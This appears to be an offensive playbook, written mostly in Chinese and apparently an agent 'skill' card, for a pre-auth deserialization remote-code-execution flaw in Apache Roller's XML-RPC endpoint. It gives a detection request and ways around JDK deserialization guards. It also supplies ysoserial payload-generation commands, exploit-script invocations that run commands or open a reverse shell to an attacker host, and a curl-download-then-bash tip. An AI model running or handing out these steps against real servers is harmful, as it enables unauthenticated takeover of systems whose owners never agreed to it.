---
name: apache-roller-xmlrpc-deser-rce
aliases: ["roller博客系统怎么打", "xmlrpc接口反序列化", "roller的xmlrpc能打吗", "博客站反序列化进后台"]
description: 'Use when Apache Roller (roller-services/xmlrpc) is reachable: ex:serializable pre-auth deserialization.'
tags: [apache-roller, xmlrpc, deserialization, preauth, rce, java, ysoserial, cve-2026-129448]
---

# CVE-2026-129448 / CVE-2026-82384 — Apache Roller XML-RPC `ex:serializable` 预认证反序列化

`POST /roller-services/xmlrpc` 在 XML 解析阶段就 `readObject()`，比任何 handler 查找和认证都早。**后台把 XML-RPC 关掉也没用**——servlet 仍映射、parser 仍跑。

## 影响

Roller **<= 6.1.5**（6.1.4 / 6.1.5 均中）；**6.1.6** 修复（2026-09），6.1.7 无变化。`xmlrpc-common-3.1.3` 三个版本字节相同，修的是 Roller 侧配置。

## 机制

`WEB-INF/web.xml` 里 `enabledForExtensions=true` → 注册 `ex:serializable` 扩展类型 → `SerializableParser.getResult()`：

```java
byte[] b = (byte[]) super.getResult();
ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(b));
return ois.readObject();   // 预认证 sink
```

## 定版 / 无害检测（先跑这个）

序列化一个保证不存在的类（如 `lab.ProbeGhost`，35 字节确定性流），base64 塞进报文：

```xml
<?xml version="1.0"?>
<methodCall xmlns:ex="http://ws.apache.org/xmlrpc/namespaces/extensions">
  <methodName>roller.probe</methodName>
  <params><param><value>
    <ex:serializable>BASE64_OF_35_BYTES</ex:serializable>
  </value></param></params>
</methodCall>
```

| 回包片段 | 判定 |
|---|---|
| `Failed to load class for result object` | **VULNERABLE**（readObject 已执行） |
| `isEnabledForExtensions() == false` / `aren't supported` / `is invalid` | PATCHED（反序列化前被拒） |

无 gadget、无副作用，可全资产扫。

## 打 RCE（两道现代 JDK 闸门）

stock 现代 Roller 上 `CommonsBeanutils1` 默认链被两道独立防线挡住：

1. **commons-collections 3.2.2**：`InvokerTransformer` 等 `readObject()` 抛 `UnsupportedOperationException`，除非 `-Dorg.apache.commons.collections.enableUnsafeSerialization=true` —— **CC1–CC7 全死**。
2. **TemplatesImpl guard**（回补到 8u341 / 11.0.16 / 17.0.4，CVE-2022-34169）：`TemplatesImpl.readObject()` 抛错，除非 `-Djdk.xml.enableTemplatesImplDeserialization=true` —— 默认 CB1 死。

可用路径（三选一）：

- **Spring/JNDI**：Roller 自带 `spring-aop/beans/context/core 5.3.39`，用 ysoserial `Spring1`（不走 TemplatesImpl）。
- **老运行时**：pre-8u341 JDK8 / pre-11.0.16 JDK11 / pre-17.0.4 JDK17 → CB1 恢复可用。
- **闸门被放宽**：确有 `enableTemplatesImplDeserialization=true` 的部署。

```bash
# 生成（JDK11 出 class-version 55，Java11 目标可载；宿主 JDK24 出 68 只能打 24）
docker run --rm -v $PWD:/dl tomcat:9-jdk11 java -jar /dl/ysoserial-all.jar CommonsBeanutils1 'id' > payload.bin

# 投递
python3 roller_exploit.py --target http://T:8080/roller-services/xmlrpc --cmd id
python3 roller_exploit.py --target http://T:8080/roller-services/xmlrpc --reverse-shell LHOST LPORT
```

## 坑

- `Runtime.exec(String)` **按空格切分、无 shell**：管道/重定向先 `curl -o /tmp/x` 落地再 `bash /tmp/x`。
- gadget 字节码版本必须 <= 目标 JDK 版本，否则 `UnsupportedClassVersionError`。
- 6.1.6 的修复只关扩展类型 + 加 `XmlRpcEnabledFilter`；直接打 6.1.6 收 `is invalid`。
- 命中判据用 OOB 回连，别信 HTTP 200（反序列化在响应前完成）。

## 来源

`Yanixos/APACHE-CVE-2026-129448`：`exploit/roller_exploit.py` + `docs/ANALYSIS.md`（含补丁 diff 与实测闸门日志）。
